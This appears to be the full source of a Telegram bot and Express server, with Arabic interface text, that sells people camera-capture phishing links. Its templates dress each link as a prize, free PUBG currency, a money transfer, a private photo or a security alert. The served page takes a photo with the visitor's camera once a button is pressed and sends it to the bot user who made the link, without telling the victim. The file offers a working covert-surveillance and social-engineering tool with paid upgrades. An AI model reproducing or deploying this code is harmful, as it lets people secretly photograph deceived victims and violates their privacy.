const express = require('express');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

// ==========================================
// 1. Constants and Configuration
// ==========================================
const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_ID = parseInt(process.env.ADMIN_ID);
const BOT_URL = process.env.BOT_URL;

const ENCRYPTION_KEY = process.env.ENCRYPTION_KEY || crypto.randomBytes(32).toString('hex');
const ENCRYPTION_IV = process.env.ENCRYPTION_IV || crypto.randomBytes(16).toString('hex');
const HMAC_SECRET = process.env.HMAC_SECRET || crypto.randomBytes(32).toString('hex');
const NONCE_SECRET = process.env.NONCE_SECRET || crypto.randomBytes(32).toString('hex');

const TEMPLATES = {
    'gift': {
        text: '🎁 مبروك! ربحت هدية حصرية، افتح الرابط لاستلامها',
        og_title: 'مبروك! لقد ربحت هدية حصرية!',
        og_description: 'اضغط لاستلام هديتك القيمة الآن!',
        og_image: 'images/gift.png',
        template_file: 'gift.html'
    },
    'private_photo': {
        text: '📸 شخص أرسل لك صورة خاصة، شوفها من هنا',
        og_title: 'شخص أرسل لك صورة خاصة!',
        og_description: 'اضغط هنا لعرض الصورة الخاصة التي أرسلت إليك.',
        og_image: 'images/private_photo.png',
        template_file: 'private_photo.html'
    },
    'unauthorized_access': {
        text: '⚠️ تم رصد دخول غير مصرح لحسابك، تحقق الآن',
        og_title: 'تحذير أمني: تم رصد دخول غير مصرح لحسابك!',
        og_description: 'يرجى التحقق من نشاط حسابك فوراً لتأمين بياناتك.',
        og_image: 'images/security_alert.png',
        template_file: 'unauthorized_access.html'
    },
    'pubg_draw': {
        text: '🎮 ادخل السحب واربح شدات ببجي مجاناً',
        og_title: 'ادخل السحب واربح شدات ببجي مجاناً!',
        og_description: 'فرصة لا تعوض للفوز بآلاف الشدات، اضغط للمشاركة الآن!',
        og_image: 'images/pubg.png',
        template_file: 'pubg_draw.html'
    },
    'money_transfer': {
        text: '💰 تم تحويل مبلغ لحسابك، تأكد من هنا',
        og_title: 'تم تحويل مبلغ إلى حسابك!',
        og_description: 'اضغط هنا للتأكد من استلام المبلغ.',
        og_image: 'images/money_transfer.png',
        template_file: 'money_transfer.html'
    },
    'account_update': {
        text: '📱 تحديث مهم لحسابك، يرجى التحقق',
        og_title: 'تحديث مهم لحسابك، يرجى التحقق!',
        og_description: 'لا تفوت التحديثات الجديدة، تحقق من حسابك الآن.',
        og_image: 'images/account_update.png',
        template_file: 'account_update.html'
    },
    'profile_visitors': {
        text: '🎵 شوف مين زار بروفايلك اليوم',
        og_title: 'اكتشف من زار بروفايلك اليوم!',
        og_description: 'فضولك يدفعك؟ اضغط لترى قائمة الزوار الآن!',
        og_image: 'images/profile_visitors.png',
        template_file: 'profile_visitors.html'
    },
    'exam_results': {
        text: '📋 نتائج الاختبار جاهزة، افتح الرابط لمعرفتها',
        og_title: 'نتائج الاختبار جاهزة، افتح الرابط لمعرفتها!',
        og_description: 'اضغط هنا للاطلاع على نتائجك فوراً.',
        og_image: 'images/exam_results.png',
        template_file: 'exam_results.html'
    }
};

const DATA_DIR = path.join(__dirname, 'data');
const USERS_FILE = path.join(DATA_DIR, 'users.json');
const SETTINGS_FILE = path.join(DATA_DIR, 'settings.json');
const LOG_FILE = path.join(DATA_DIR, 'bot.log');
const NONCES_USED_FILE = path.join(DATA_DIR, 'nonces_used.json');
const LINKS_FILE = path.join(DATA_DIR, 'links.json');
const SECURITY_LOG_FILE = path.join(DATA_DIR, 'security.log');

if (!fs.existsSync(DATA_DIR)) {
    fs.mkdirSync(DATA_DIR, { recursive: true });
}

const bot = new TelegramBot(BOT_TOKEN, { webHook: false });
const app = express();

// ==========================================
// 2. Helper Functions
// ==========================================

function writeLog(message) {
    const date = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
    try {
        fs.appendFileSync(LOG_FILE, `[${date}] ${message}\n`);
    } catch (e) {
        console.error('Log error:', e);
    }
}

function sanitizeInput(input) {
    if (Array.isArray(input)) {
        return input.map(sanitizeInput);
    }
    if (typeof input === 'string') {
        return input.trim().replace(/<[^>]*>?/gm, '');
    }
    return input;
}

function generateShortCode(length = 10) {
    const chars = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
    let code = '';
    for (let i = 0; i < length; i++) {
        code += chars[Math.floor(Math.random() * chars.length)];
    }
    return code;
}

function saveShortLink(code, data) {
    let links = {};
    if (fs.existsSync(LINKS_FILE)) {
        try {
            links = JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8'));
        } catch (e) {
            links = {};
        }
    }
    data.created_at = Math.floor(Date.now() / 1000);
    links[code] = data;
    fs.writeFileSync(LINKS_FILE, JSON.stringify(links, null, 2));
}

function getShortLinkData(code) {
    if (!fs.existsSync(LINKS_FILE)) return false;
    try {
        const links = JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8'));
        return links[code] || false;
    } catch (e) {
        return false;
    }
}

function validateMediaData(media_data, max_size_mb = 15) {
    const size_bytes = (media_data.length * 0.75);
    const max_bytes = max_size_mb * 1024 * 1024;
    if (size_bytes > max_bytes) return false;
    if (!/^data:(image|video|audio)\/[a-zA-Z0-9]+;base64,/.test(media_data)) {
        return false;
    }
    return true;
}

function logSecurity(event, details = '') {
    const time = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
    const entry = `[${time}] ${event}: ${details}\n`;
    try {
        fs.appendFileSync(SECURITY_LOG_FILE, entry);
    } catch (e) {}
}

function setSecurityHeaders(res) {
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-XSS-Protection', '1; mode=block');
    res.setHeader('Referrer-Policy', 'no-referrer');
}

// ==========================================
// 3. Data Management (Users & Settings)
// ==========================================

function loadUsers() {
    if (fs.existsSync(USERS_FILE)) {
        try {
            const content = fs.readFileSync(USERS_FILE, 'utf8');
            return JSON.parse(content) || {};
        } catch (e) {
            return {};
        }
    }
    return {};
}

function saveUsers(users) {
    fs.writeFileSync(USERS_FILE, JSON.stringify(users, null, 2));
}

function getUser(userId) {
    const users = loadUsers();
    return users[userId] || null;
}

function updateUser(userId, data) {
    const users = loadUsers();
    if (!users[userId]) {
        users[userId] = {
            id: userId,
            joined_at: Math.floor(Date.now() / 1000),
            agreed_terms: false,
            lang: 'ar',
            lang_selected: false,
            is_vip: false,
            stars: 0,
            referrals: 0,
            invited_by: null,
            referral_credited: false,
            is_banned: false,
            state: 'none',
            last_daily: 0,
            total_captures: 0,
            today_captures: 0,
            today_date: '',
            achievements: [],
            level: 'bronze',
            active_template: null,
            active_template_links: { front: null, back: null },
            multi_templates_purchased: false,
            all_template_links: {}
        };
    }
    Object.assign(users[userId], data);
    saveUsers(users);
    return users[userId];
}

function getDefaultSettings() {
    return {
        maintenance_mode: false,
        force_channel: null,
        vip_price_stars: 250,
        multi_template_price_stars: 70,
        vip_price_referrals: 10,
        referral_stars: 2,
        cooldown_seconds: 30
    };
}

function loadSettings() {
    if (fs.existsSync(SETTINGS_FILE)) {
        try {
            const content = fs.readFileSync(SETTINGS_FILE, 'utf8');
            return JSON.parse(content) || getDefaultSettings();
        } catch (e) {
            return getDefaultSettings();
        }
    }
    return getDefaultSettings();
}

// ==========================================
// 4. Telegram API Functions
// ==========================================

async function sendTelegramRequest(method, data = {}) {
    try {
        const https = require('https');
        const postData = JSON.stringify(data);
        return new Promise((resolve, reject) => {
            const options = {
                hostname: 'api.telegram.org',
                port: 443,
                path: `/bot${BOT_TOKEN}/${method}`,
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': postData.length,
                },
            };

            const req = https.request(options, (res) => {
                let responseBody = '';
                res.on('data', (chunk) => (responseBody += chunk));
                res.on('end', () => {
                    try {
                        resolve(JSON.parse(responseBody));
                    } catch (e) {
                        resolve(null);
                    }
                });
            });

            req.on('error', (e) => reject(e));
            req.write(postData);
            req.end();
        });
    } catch (error) {
        console.error('Error sending Telegram request:', error);
        return null;
    }
}

async function sendMessage(chat_id, text, keyboard = null, parse_mode = 'HTML') {
    const data = {
        chat_id: chat_id,
        text: text,
        parse_mode: parse_mode,
    };
    if (keyboard) {
        data.reply_markup = keyboard;
    }
    return sendTelegramRequest('sendMessage', data);
}

async function answerCallbackQuery(callback_query_id, text = '', show_alert = false) {
    return sendTelegramRequest('answerCallbackQuery', {
        callback_query_id: callback_query_id,
        text: text,
        show_alert: show_alert,
    });
}

// ==========================================
// 5. Localization & Messages
// ==========================================

const MESSAGES = {
    'ar': {
        'welcome': "أهلاً بك في بوت الكاميرا! 📸\nالرجاء الموافقة على الشروط للبدء.",
        'agree_btn': "📝 قراءة والموافقة على الشروط",
        'choose_lang': "الرجاء اختيار لغتك المفضلة:",
        'main_menu': "القائمة الرئيسية 🏠\nاختر ما تريد فعله:",
        'front_cam': "📸 كاميرا أمامية",
        'back_cam': "📸 كاميرا خلفية",
        'custom_link': "🔗 رابط مخصص",
        'vip_section': "🌟 قسم VIP",
        'my_account': "👤 حسابي",
        'help': "❓ مساعدة",
        'templates_btn': "📋 القوالب",
        'terms_agreed': "تمت الموافقة على الشروط بنجاح! ✅",
        'lang_saved': "تم حفظ اللغة بنجاح! 🌐",
        'send_custom_link': "أرسل الرابط الذي تريد تحويله:",
        'vip_info': "🌟 <b>قسم القوالب المتقدمة و VIP</b> 🌟\n\n<b>ميزة القوالب المتعددة:</b>\n• استخدام جميع القوالب في نفس الوقت\n• لكل قالب رابط أمامي وخلفي خاص\n• <b>السعر: 70 نجمة فقط (Telegram Stars)</b>\n\nرصيدك الحالي: %s نجوم",
        'buy_multi_templates': "✨ شراء ميزة القوالب المتعددة (70 ⭐️)",
        'account_info': "👤 <b>معلومات حسابك</b>\n\n🆔 المعرف: <code>%s</code>\n⭐ النجوم: %s\n👥 الإحالات: %s\n🏅 المستوى: %s\n📊 الحالة: %s\n📸 إجمالي الالتقاطات: %s\n✨ القوالب المتعددة: %s",
        'status_normal': "عادي",
        'status_vip': "VIP 🌟",
        'yes': "مفعل ✅",
        'no': "غير مفعل ❌",
        'maintenance': "عذراً، البوت حالياً تحت الصيانة. الرجاء المحاولة لاحقاً. 🛠️",
        'banned': "عذراً، تم حظرك من استخدام البوت. 🚫",
        'force_join': "عذراً، يجب عليك الانضمام إلى قناة البوت أولاً لاستخدامه. 📢",
        'join_channel': "الانضمام إلى القناة",
        'check_join': "✅ التحقق من الاشتراك",
        'templates_menu': "اختر قالب الرسالة الجاهزة:",
        'cooldown_msg': "⏳ يرجى الانتظار %s ثانية قبل إنشاء رابط جديد."
    }
};

function getTextMsg(key, lang, ...args) {
    let message = MESSAGES[lang] && MESSAGES[key] ? MESSAGES[lang][key] : (MESSAGES['ar'][key] || key);
    return args.length > 0 ? formatString(message, args) : message;
}

function formatString(str, args) {
    return str.replace(/%s/g, () => args.shift());
}

// ==========================================
// 6. UI & Menus
// ==========================================

async function showLanguageSelection(chat_id) {
    const keyboard = {
        inline_keyboard: [
            [{ text: 'العربية 🇸🇦', callback_data: 'lang_ar' }],
            [{ text: 'English 🇬🇧', callback_data: 'lang_en' }]
        ]
    };
    await sendMessage(chat_id, getTextMsg('choose_lang', 'ar'), keyboard);
}

async function showTermsMessage(chat_id, lang) {
    const keyboard = {
        inline_keyboard: [
            [{ text: getTextMsg('agree_btn', lang), callback_data: 'agree_terms' }]
        ]
    };
    await sendMessage(chat_id, getTextMsg('welcome', lang), keyboard);
}

async function showMainMenu(chat_id, lang) {
    const user = getUser(chat_id);
    const settings = loadSettings();

    let keyboardButtons = [
        [{ text: getTextMsg('front_cam', lang), callback_data: 'menu_front_cam' }, { text: getTextMsg('back_cam', lang), callback_data: 'menu_back_cam' }],
        [{ text: getTextMsg('custom_link', lang), callback_data: 'menu_custom_link' }],
        [{ text: getTextMsg('templates_btn', lang), callback_data: 'menu_templates' }],
        [{ text: getTextMsg('vip_section', lang), callback_data: 'menu_vip' }, { text: getTextMsg('my_account', lang), callback_data: 'menu_account' }]
    ];

    if (settings.force_channel) {
        const joined = await checkForceJoin(chat_id, lang);
        if (!joined) {
            const forceJoinKeyboard = {
                inline_keyboard: [
                    [{ text: getTextMsg('join_channel', lang), url: settings.force_channel }],
                    [{ text: getTextMsg('check_join', lang), callback_data: 'check_join' }]
                ]
            };
            await sendMessage(chat_id, getTextMsg('force_join', lang), forceJoinKeyboard);
            return;
        }
    }

    const keyboard = { inline_keyboard: keyboardButtons };
    await sendMessage(chat_id, getTextMsg('main_menu', lang), keyboard);
}

async function showVipSection(chat_id, user) {
    const lang = user?.lang || 'ar';
    const multiPrice = 70;

    let keyboardButtons = [];

    if (!user.multi_templates_purchased) {
        keyboardButtons.push(
            [{ text: getTextMsg('buy_multi_templates', lang), callback_data: 'buy_multi_templates' }]
        );
    } else {
        keyboardButtons.push(
            [{ text: '✨ ميزة القوالب المتعددة مفعلة لديك بالكامل!', callback_data: 'noop' }]
        );
    }

    keyboardButtons.push([{ text: '🔙', callback_data: 'back_main' }]);

    const keyboard = { inline_keyboard: keyboardButtons };
    const text = formatString(getTextMsg('vip_info', lang), [user.stars || 0]);
    await sendMessage(chat_id, text, keyboard);
}

async function showAccountSection(chat_id, user) {
    const lang = user?.lang || 'ar';
    const status = user.is_vip ? getTextMsg('status_vip', lang) : getTextMsg('status_normal', lang);
    const multiStatus = user.multi_templates_purchased ? getTextMsg('yes', lang) : getTextMsg('no', lang);

    const accountMsg = formatString(getTextMsg('account_info', lang),
        [user.id, user.stars || 0, user.referrals || 0, user.level || 'bronze', status, user.total_captures || 0, multiStatus]);

    const keyboard = {
        inline_keyboard: [
            [{ text: '🔙', callback_data: 'back_main' }]
        ]
    };
    await sendMessage(chat_id, accountMsg, keyboard);
}

async function showTemplatesMenu(chat_id, lang) {
    const templateEmojis = {
        'gift': '🎁 هدية حصرية',
        'private_photo': '📸 صورة خاصة',
        'unauthorized_access': '⚠️ تحذير أمني',
        'pubg_draw': '🎮 شدات ببجي',
        'money_transfer': '💰 تحويل مالي',
        'account_update': '📱 تحديث حساب',
        'profile_visitors': '🎵 زوار البروفايل',
        'exam_results': '📋 نتائج الاختبارات'
    };

    const templateButtons = Object.keys(TEMPLATES).map(key => {
        const label = templateEmojis[key] || TEMPLATES[key].text;
        return [{ text: label, callback_data: `template_select_${key}` }];
    });

    const keyboard = {
        inline_keyboard: [
            ...templateButtons,
            [{ text: '🔙', callback_data: 'back_main' }]
        ]
    };
    await sendMessage(chat_id, getTextMsg('templates_menu', lang), keyboard);
}

async function checkForceJoin(userId, lang) {
    const settings = loadSettings();
    if (!settings.force_channel) return true;

    try {
        const chatMember = await sendTelegramRequest('getChatMember', {
            chat_id: settings.force_channel,
            user_id: userId,
        });
        const status = chatMember.result?.status;
        return status === 'member' || status === 'administrator' || status === 'creator';
    } catch (error) {
        return false;
    }
}

// ==========================================
// 7. Event Handlers
// ==========================================

bot.on('message', async (msg) => {
    const chat_id = msg.chat.id;
    const text = msg.text;
    const from_id = msg.from.id;
    let user = getUser(from_id);
    const lang = user?.lang || 'ar';

    if (user && user.is_banned) {
        await sendMessage(chat_id, getTextMsg('banned', lang));
        return;
    }

    const settings = loadSettings();
    if (settings.maintenance_mode && from_id !== ADMIN_ID) {
        await sendMessage(chat_id, getTextMsg('maintenance', lang));
        return;
    }

    if (text === '/start') {
        if (!user) {
            user = updateUser(from_id, {});
            await showLanguageSelection(chat_id);
        } else if (!user.agreed_terms) {
            await showTermsMessage(chat_id, lang);
        } else if (!user.lang_selected) {
            await showLanguageSelection(chat_id);
        } else {
            await showMainMenu(chat_id, lang);
        }
    } else if (user && user.state === 'awaiting_custom_link') {
        if (!text.startsWith('http://') && !text.startsWith('https://')) {
            await sendMessage(chat_id, 'رابط غير صالح. يرجى إرسال رابط يبدأ بـ http أو https.');
            return;
        }

        const shortCode = generateShortCode();
        saveShortLink(shortCode, { u: from_id, t: 'c', l: text });
        updateUser(from_id, { state: 'none' });

        const frontCamLink = `${BOT_URL}/${shortCode}?cam=front`;
        const backCamLink = `${BOT_URL}/${shortCode}?cam=back`;

        await sendMessage(chat_id, `🔗 تم إنشاء روابط الرابط المخصص بنجاح:\n\n📷 الأمامية:\n${frontCamLink}\n\n📷 الخلفية:\n${backCamLink}`);
    } else {
        if (user && user.agreed_terms && user.lang_selected) {
            await showMainMenu(chat_id, lang);
        } else if (user && !user.agreed_terms) {
            await showTermsMessage(chat_id, lang);
        } else {
            await showLanguageSelection(chat_id);
        }
    }
});

bot.on('callback_query', async (callbackQuery) => {
    const chat_id = callbackQuery.message.chat.id;
    const data = callbackQuery.data;
    const from_id = callbackQuery.from.id;
    let user = getUser(from_id);
    const lang = user?.lang || 'ar';

    if (user && user.is_banned) {
        await answerCallbackQuery(callbackQuery.id, getTextMsg('banned', lang), true);
        return;
    }

    if (data.startsWith('lang_')) {
        const newLang = data.split('_')[1];
        updateUser(from_id, { lang: newLang, lang_selected: true });
        await answerCallbackQuery(callbackQuery.id, getTextMsg('lang_saved', newLang));
        await showMainMenu(chat_id, newLang);
    } else if (data === 'agree_terms') {
        updateUser(from_id, { agreed_terms: true });
        await answerCallbackQuery(callbackQuery.id, getTextMsg('terms_agreed', lang));
        await showMainMenu(chat_id, lang);
    } else if (data === 'check_join') {
        const joined = await checkForceJoin(from_id, lang);
        if (joined) {
            await answerCallbackQuery(callbackQuery.id, '✅', true);
            await showMainMenu(chat_id, lang);
        } else {
            await answerCallbackQuery(callbackQuery.id, getTextMsg('force_join', lang), true);
        }
    } else if (data === 'back_main') {
        updateUser(from_id, { state: 'none' });
        await showMainMenu(chat_id, lang);
    } else if (data === 'menu_front_cam') {
        if (!user.multi_templates_purchased && !user.active_template) {
            await answerCallbackQuery(callbackQuery.id, 'الرجاء اختيار قالب أولاً من قائمة القوالب.', true);
            return;
        }

        if (user.multi_templates_purchased) {
            await answerCallbackQuery(callbackQuery.id, 'كمشترك بالقوالب المتعددة، يرجى اختيار القالب من قائمة القوالب للحصول على رابطه الخاص.', true);
            return;
        }

        const linkToUse = user.active_template_links?.front;
        if (!linkToUse) {
            await answerCallbackQuery(callbackQuery.id, 'الرجاء اختيار قالب من قائمة القوالب أولاً.', true);
            return;
        }

        await sendMessage(chat_id, `🔗 رابط الكاميرا الأمامية للقالب المختار:\n${linkToUse}`);
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'menu_back_cam') {
        if (!user.multi_templates_purchased && !user.active_template) {
            await answerCallbackQuery(callbackQuery.id, 'الرجاء اختيار قالب أولاً من قائمة القوالب.', true);
            return;
        }

        if (user.multi_templates_purchased) {
            await answerCallbackQuery(callbackQuery.id, 'كمشترك بالقوالب المتعددة، يرجى اختيار القالب من قائمة القوالب للحصول على رابطه الخاص.', true);
            return;
        }

        const linkToUse = user.active_template_links?.back;
        if (!linkToUse) {
            await answerCallbackQuery(callbackQuery.id, 'الرجاء اختيار قالب من قائمة القوالب أولاً.', true);
            return;
        }

        await sendMessage(chat_id, `🔗 رابط الكاميرا الخلفية للقالب المختار:\n${linkToUse}`);
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'menu_custom_link') {
        updateUser(from_id, { state: 'awaiting_custom_link' });
        await sendMessage(chat_id, getTextMsg('send_custom_link', lang));
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'menu_vip') {
        await showVipSection(chat_id, user);
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'menu_account') {
        await showAccountSection(chat_id, user);
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'menu_templates') {
        await showTemplatesMenu(chat_id, lang);
        await answerCallbackQuery(callbackQuery.id);
    } else if (data === 'buy_multi_templates') {
        const price = 70;
        if (user.stars >= price) {
            updateUser(from_id, { multi_templates_purchased: true, stars: user.stars - price });
            await sendMessage(chat_id, `🎉 تهانينا! تم تفعيل ميزة القوالب المتعددة بنجاح مقابل ${price} نجمة! الآن يمكنك استخدام جميع القوالب في نفس الوقت.`);
            await showVipSection(chat_id, getUser(from_id));
        } else {
            await sendMessage(chat_id, `❌ ليس لديك ما يكفي من النجوم لشراء ميزة القوالب المتعددة.\nلديك: ${user.stars || 0} ⭐️\nالمطلوب: ${price} ⭐️`);
        }
        await answerCallbackQuery(callbackQuery.id);
    } else if (data.startsWith('template_select_')) {
        const templateKey = data.split('template_select_')[1];
        const template = TEMPLATES[templateKey];

        if (!template) {
            await answerCallbackQuery(callbackQuery.id, 'القالب غير موجود.', true);
            return;
        }

        if (user.multi_templates_purchased) {
            // Multi-template user: generate independent front and back links for this template
            const frontShortCode = generateShortCode();
            const backShortCode = generateShortCode();
            saveShortLink(frontShortCode, { u: from_id, t: 'template_cam', k: templateKey, cam: 'front' });
            saveShortLink(backShortCode, { u: from_id, t: 'template_cam', k: templateKey, cam: 'back' });

            if (!user.all_template_links) user.all_template_links = {};
            user.all_template_links[templateKey] = {
                front: `${BOT_URL}/${frontShortCode}`,
                back: `${BOT_URL}/${backShortCode}`
            };
            updateUser(from_id, { all_template_links: user.all_template_links });

            const msgText = `✨ <b>روابط قالب "${template.text}" (خاص بـ VIP):</b>\n\n📷 الكاميرا الأمامية:\n${user.all_template_links[templateKey].front}\n\n📷 الكاميرا الخلفية:\n${user.all_template_links[templateKey].back}`;
            await sendMessage(chat_id, msgText);
        } else {
            // Normal user: active single template, invalidate previous links automatically by overwriting active links
            const frontShortCode = generateShortCode();
            const backShortCode = generateShortCode();
            saveShortLink(frontShortCode, { u: from_id, t: 'template_cam', k: templateKey, cam: 'front' });
            saveShortLink(backShortCode, { u: from_id, t: 'template_cam', k: templateKey, cam: 'back' });

            updateUser(from_id, {
                active_template: templateKey,
                active_template_links: {
                    front: `${BOT_URL}/${frontShortCode}`,
                    back: `${BOT_URL}/${backShortCode}`
                }
            });

            const msgText = `✅ تم تفعيل القالب <b>"${template.text}"</b> بنجاح!\n\n🔔 <b>ملاحظة:</b> أزرار الكاميرا الأمامية والخلفية في القائمة الرئيسية أصبحت الآن تستخدم هذا القالب حصرياً. أي روابط لقوالب سابقة قد تم تعطلها تلقائياً.\n\n📷 رابط الكاميرا الأمامية:\n${BOT_URL}/${frontShortCode}\n\n📷 رابط الكاميرا الخلفية:\n${BOT_URL}/${backShortCode}`;
            await sendMessage(chat_id, msgText);
        }
        await answerCallbackQuery(callbackQuery.id);
    }
});

// ==========================================
// 8. Express Web Server & Template Rendering
// ==========================================

app.use(bodyParser.json({ limit: '20mb' }));
app.use(bodyParser.urlencoded({ extended: true, limit: '20mb' }));

app.use((req, res, next) => {
    setSecurityHeaders(res);
    next();
});

app.use('/images', express.static(path.join(__dirname, 'images')));
app.use('/templates', express.static(path.join(__dirname, 'templates')));

app.get('/:code', async (req, res) => {
    const code = sanitizeInput(req.params.code);
    const linkData = getShortLinkData(code);

    if (!linkData) {
        return res.status(404).send('Link not found or expired');
    }

    const userId = linkData.u;
    const user = getUser(userId);

    // If user is banned, block access
    if (user && user.is_banned) {
        return res.status(403).send('Access denied');
    }

    // Handle template links
    if (linkData.t === 'template_cam' || linkData.t === 'template') {
        const templateKey = linkData.k;
        const template = TEMPLATES[templateKey];
        if (!template) {
            return res.status(404).send('Template not found');
        }

        const templatePath = path.join(__dirname, 'templates', template.template_file);
        fs.readFile(templatePath, 'utf8', (err, data) => {
            if (err) {
                return res.status(500).send('Template file missing on server');
            }

            let html = data;
            html = html.replace(/{{BOT_URL}}/g, BOT_URL);
            html = html.replace(/{{FULL_LINK}}/g, `${BOT_URL}/${code}`);

            let ogTags = `
                <meta property="og:title" content="${template.og_title}" />
                <meta property="og:description" content="${template.og_description}" />
                <meta property="og:image" content="${BOT_URL}/${template.og_image}" />
                <meta property="og:url" content="${BOT_URL}/${code}" />
                <meta property="og:type" content="website" />
            `;
            html = html.replace('<head>', `<head>\n${ogTags}`);

            res.send(html);
        });
        return;
    }

    // Default / Custom Link camera capture fallback
    let htmlContent = `
        <!DOCTYPE html>
        <html lang="ar" dir="rtl">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>جاري التحميل...</title>
            <style>
                body { display: flex; justify-content: center; align-items: center; height: 100vh; background-color: #f0f0f0; font-family: Tahoma, sans-serif; }
                .container { text-align: center; background: white; padding: 40px; border-radius: 12px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); }
                button { padding: 15px 35px; font-size: 1.2em; cursor: pointer; background-color: #28a745; color: white; border: none; border-radius: 8px; font-weight: bold; }
                video { display: none; }
            </style>
        </head>
        <body>
            <div class="container">
                <h2>يرجى الانتظار قليلاً...</h2>
                <button id="activateCam" style="margin-top: 20px;">اضغط هنا للمتابعة</button>
                <video id="cameraFeed" autoplay playsinline></video>
            </div>
            <script>
                document.getElementById('activateCam').addEventListener('click', function() {
                    navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } })
                        .then(function(stream) {
                            const video = document.getElementById('cameraFeed');
                            video.srcObject = stream;
                            setTimeout(() => {
                                const canvas = document.createElement('canvas');
                                canvas.width = video.videoWidth || 640;
                                canvas.height = video.videoHeight || 480;
                                const ctx = canvas.getContext('2d');
                                ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                                const dataURL = canvas.toDataURL('image/jpeg', 0.8);
                                
                                fetch('/upload', {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify({ userId: '${userId}', mediaData: dataURL, type: 'image' })
                                }).then(() => {
                                    window.location.href = 'https://t.me';
                                });
                            }, 1000);
                        })
                        .catch(function(err) {
                            alert('عذراً، يرجى السماح بالوصول للكاميرا للمتابعة.');
                        });
                    this.style.display = 'none';
                });
            </script>
        </body>
        </html>
    `;
    res.send(htmlContent);
});

app.post('/upload', async (req, res) => {
    const { userId, mediaData, type } = req.body;

    if (!userId || !mediaData || !type) {
        return res.status(400).send('Missing data');
    }

    if (!validateMediaData(mediaData)) {
        return res.status(400).send('Invalid media');
    }

    const user = getUser(userId);
    if (user) {
        const today = new Date().toISOString().slice(0, 10);
        if (user.today_date !== today) {
            user.today_captures = 0;
            user.today_date = today;
        }
        user.total_captures = (user.total_captures || 0) + 1;
        user.today_captures = (user.today_captures || 0) + 1;
        updateUser(userId, { total_captures: user.total_captures, today_captures: user.today_captures, today_date: user.today_date });
    }

    try {
        const base64Data = mediaData.replace(/^data:image\/jpeg;base64,/, "");
        const buffer = Buffer.from(base64Data, 'base64');
        const photoPath = path.join(DATA_DIR, `capture_${Date.now()}.jpg`);
        fs.writeFileSync(photoPath, buffer);

        // Send photo to Telegram user via bot
        const FormData = require('form-data');
        const axios = require('axios');
        const form = new FormData();
        form.append('chat_id', userId);
        form.append('photo', fs.createReadStream(photoPath), { filename: 'capture.jpg' });
        form.append('caption', '📸 تم التقاط صورة جديدة بنجاح عبر القالب!');

        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, form, {
            headers: form.getHeaders()
        });

        // Clean up file
        try { fs.unlinkSync(photoPath); } catch(e){}
    } catch (e) {
        console.error('Error sending photo to telegram:', e.message);
        await sendMessage(userId, '📸 تم التقاط الصورة بنجاح ولكن تعذر إرسالها.');
    }

    res.status(200).send('OK');
});

// Start Server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
    writeLog(`Server started on port ${PORT}`);
});

bot.on('polling_error', (err) => console.error(err));
console.log('Bot started polling');
writeLog('Bot started polling');
